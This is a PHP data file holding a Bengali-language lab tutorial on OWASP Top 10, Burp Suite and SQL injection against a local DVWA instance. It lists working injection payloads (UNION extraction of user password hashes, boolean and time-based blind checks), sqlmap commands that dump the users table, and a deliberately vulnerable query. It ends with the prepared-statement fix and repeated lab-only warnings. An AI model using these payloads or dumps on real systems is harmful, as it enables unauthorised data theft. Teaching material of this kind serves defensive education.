<?php
return [
    'title'   => 'Cyber Security Lab 8: Web Hacking 1 – OWASP Top 10, Burp Suite ও SQL Injection (DVWA)',
    'cat'     => 'security',
    'date'    => '2026-10-30',
    'level'   => 'Intermediate',
    'time'    => '70 min lab',
    'image'   => '/images/blog/sec-lab-08-web-owasp-sql-injection.svg',
    'summary' => 'Burp Suite proxy setup, OWASP Top 10 পরিচিতি, DVWA-তে SQL injection (error-based, UNION, blind), sqlmap দিয়ে automation, hash dump, এবং সবচেয়ে গুরুত্বপূর্ণ – prepared statement দিয়ে সঠিক সমাধান। শুধু নিজের lab-এর DVWA-তে।',
    'lab'     => <<<'LAB'
@overview
Web application সবচেয়ে বড় attack surface। **OWASP Top 10** হলো সবচেয়ে সাধারণ web দুর্বলতার তালিকা। এই lab-এ **SQL Injection** (A03)-এ গভীরভাবে যাব, কারণ এটা এখনো database ফাঁসের প্রধান কারণ।

OWASP Top 10 (2021) | উদাহরণ | কোন lab
A01 Broken Access Control | IDOR, path traversal | Lab 9
A02 Cryptographic Failures | plain-text, weak TLS | Lab 2
A03 Injection | SQLi, command injection | Lab 8, 9
A04 Insecure Design | — | review
A05 Security Misconfig | default creds, verbose error | Lab 7
A07 Auth Failures | weak password, no lockout | Lab 10

> warn: শুধু নিজের lab-এর DVWA/Mutillidae বা অনুমোদিত target-এ। অন্যের website-এ এক character SQLi চেষ্টাও অপরাধ।

@scenario
Lab 7-এ Metasploitable-এ DVWA পেয়েছেন (`http://192.168.56.20/dvwa`, admin/password, Security = Low)। লক্ষ্য: Burp দিয়ে request intercept, SQL injection খুঁজে exploit করে user ও password hash বের করা, তারপর সঠিক fix লেখা।

@objectives
- Burp Suite proxy ও browser
- OWASP Top 10 পরিচিতি
- SQL injection খোঁজা (error-based)
- UNION-based data extraction
- Blind SQLi (boolean/time)
- sqlmap automation
- Prepared statement দিয়ে সমাধান

@requirements
- Lab 5-এর Kali + DVWA (Metasploitable বা আলাদা DVWA VM)
- Burp Suite Community (Kali-তে আছে), FoxyProxy
- DVWA Security = Low

@topology
Browser + Burp → DVWA → database (hash dump)। (উপরের diagram)

@table
Technique | payload | ফল
Detect | `1'` | SQL error
Boolean | `1' AND 1=1-- -` vs `1' AND 1=2-- -` | ভিন্ন সাড়া
Columns | `1' ORDER BY 2-- -` | কত column
UNION | `1' UNION SELECT user,password FROM users-- -` | data
Blind time | `1' AND SLEEP(5)-- -` | delay

@step Burp Suite proxy setup
#purpose
Browser ও app-এর মাঝে বসে প্রতিটা request দেখা ও বদলানো।
#config
1. Burp → Proxy → **Proxy settings**: listener 127.0.0.1:8080।
2. Browser (Firefox)-এ FoxyProxy → 127.0.0.1:8080।
3. Burp-এর CA certificate (`http://burp` → CA cert) browser-এ import (HTTPS intercept)।
4. Proxy → Intercept on → DVWA login করুন → Burp-এ request দেখা যায়।
<figure class="lab-fig"><img src="/images/blog/sec/sec-burp-repeater.svg" alt="Burp Suite Repeater with a SQL injection UNION query and the response showing password hashes" loading="lazy"><figcaption>Burp Repeater: একই request বারবার বদলে পাঠানো – injection test করার মূল জায়গা।</figcaption></figure>
#explain
Request-এ **right-click → Send to Repeater** দিয়ে বারবার payload বদলে পাঠানো যায়। Intercept off রেখে browse করলেও সব HTTP history-তে জমে।
#expected
Burp DVWA-র request ধরতে পারে।

@step SQL injection খোঁজা
#purpose
Input database query-তে যাচ্ছে কিনা পরীক্ষা।
#config
DVWA → SQL Injection → User ID box-এ:
[[term title="Detection"]]
Input:  1'
Output: You have an error in your SQL syntax ...
Input:  1' AND 1=1-- -      → user shown
Input:  1' AND 1=2-- -      → nothing
[[/term]]
#explain
- `'` দিলে error = input quote-এর ভেতরে যাচ্ছে, escape হচ্ছে না।
- `1=1` (সত্য) vs `1=2` (মিথ্যা)-এ ভিন্ন সাড়া = boolean injection নিশ্চিত।
- `-- -` বাকি query comment করে দেয়।
#expected
Injection নিশ্চিত।

@step UNION-based data extraction
#purpose
অন্য table (users)-এর data page-এ টেনে আনা।
#config
[[term title="UNION injection"]]
1' ORDER BY 2-- -          → ok
1' ORDER BY 3-- -          → error  (so 2 columns)
1' UNION SELECT 1,2-- -     → "1" and "2" shown (injectable columns)
1' UNION SELECT user,password FROM users-- -
→ admin : 5f4dcc3b5aa765d61d8327deb882cf99
→ gordonb : e99a18c428cb38d5f260853678922e03
1' UNION SELECT table_name,2 FROM information_schema.tables-- -
[[/term]]
#explain
- `ORDER BY` দিয়ে column সংখ্যা বের করা হয়।
- `UNION SELECT` দিয়ে যেকোনো table-এর data ঐ column-এ আনা যায়।
- `information_schema` দিয়ে পুরো database-এর গঠন (table, column) জানা যায়।
#expected
Username ও password hash।

@step Blind SQLi
#purpose
Error/data না দেখালেও (blind) data বের করা।
#config
[[term title="Blind injection"]]
Boolean:  1' AND SUBSTRING(database(),1,1)='d'-- -   → true/false দিয়ে এক এক অক্ষর
Time:     1' AND IF(1=1,SLEEP(5),0)-- -               → 5s delay = true
[[/term]]
#explain
Blind-এ সরাসরি data নেই; প্রতিটা অক্ষর true/false (page বদল) বা delay (SLEEP) দিয়ে অনুমান করে বের করতে হয় – ধীর, তাই automation (sqlmap)।
#expected
Blind-এও data বের করা যায় (ধীরে)।

@step sqlmap automation
#purpose
হাতে না করে tool দিয়ে পুরো database dump।
#config
[[term title="sqlmap"]]
$ sqlmap -u "http://192.168.56.20/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
    --cookie="security=low; PHPSESSID=..." --batch
$ sqlmap -u "..." --cookie="..." --dbs                 # databases
$ sqlmap -u "..." --cookie="..." -D dvwa --tables
$ sqlmap -u "..." --cookie="..." -D dvwa -T users --dump
[[/term]]
#explain
sqlmap injection ধরন নিজে বের করে, WAF bypass tamper script-ও আছে। Dump করা hash পরের ধাপে crack (Lab 10)। sqlmap শক্তিশালী – শুধু নিজের/অনুমোদিত target-এ।
#expected
Users table dump, hash সহ।

@step সমাধান: prepared statement
#purpose
Attack শেখার আসল উদ্দেশ্য – ঠিক করা। SQLi-র মূল fix input আলাদা রাখা।
#config
দুর্বল (vulnerable):
<pre class="code"><code>$q = "SELECT * FROM users WHERE id = '" . $_GET['id'] . "'";   // BAD</code></pre>
সঠিক (prepared statement):
<pre class="code"><code>$stmt = $pdo-&gt;prepare("SELECT first_name,last_name FROM users WHERE user_id = ?");
$stmt-&gt;execute([ $_GET['id'] ]);   // input আলাদা, query-র অংশ নয়</code></pre>
#explain
- **Parameterised query / prepared statement** input-কে data হিসেবে পাঠায়, code হিসেবে নয় – SQLi বন্ধ।
- অতিরিক্ত স্তর: input validation (whitelist), least-privilege DB user, WAF, generic error (verbose error নয়)।
- DVWA-তে Security "High" করে দেখুন একই payload আর কাজ করে না।
#expected
Fix-এর পরে payload ব্যর্থ।

@verify
- Burp intercept ও Repeater কাজ করে।
- UNION দিয়ে user ও hash বের।
- sqlmap database dump করে।
- DVWA "High"/prepared statement-এ injection ব্যর্থ।

@trouble
Problem | Cause | Fix
Burp HTTPS error | CA cert নেই | Burp CA browser-এ import
Injection কাজ করে না | DVWA Security High | Low করুন (শেখার জন্য)
sqlmap "not injectable" | cookie/CSRF | সঠিক cookie, `--csrf-token`
UNION error | column সংখ্যা ভুল | ORDER BY দিয়ে বের করুন
Error দেখায় না | blind | boolean/time technique

@summary
Burp proxy সেট করে OWASP Top 10-এর injection শ্রেণি বুঝলাম, DVWA-তে error, UNION ও blind SQL injection হাতে চালালাম, sqlmap দিয়ে automate করলাম, এবং prepared statement দিয়ে সঠিক সমাধান শিখলাম – শুধু নিজের lab-এ।

@outcomes
- Burp Suite দিয়ে web request বিশ্লেষণ করতে পারবেন
- SQL injection খুঁজে exploit করতে পারবেন
- sqlmap ব্যবহার করতে পারবেন
- SQLi-র সঠিক প্রতিরোধ লিখতে পারবেন

@practice
1. Mutillidae-তে একই SQLi খুঁজুন (ভিন্ন context)।
2. sqlmap দিয়ে `--os-shell` চেষ্টা করুন (DB থেকে OS command)।
3. DVWA-র source দেখে Low/Medium/High-এর কোডের পার্থক্য লিখুন।

@seo
description: Cyber Security Lab 8 বাংলায়: web hacking OWASP Top 10, Burp Suite proxy, SQL injection DVWA, UNION blind injection, sqlmap ও prepared statement সমাধান – ethical hacking হাতে-কলমে, নিজের lab-এ।
keywords: SQL injection bangla, OWASP top 10, burp suite tutorial, sqlmap, DVWA, web hacking, prepared statement, web application security
LAB,
];
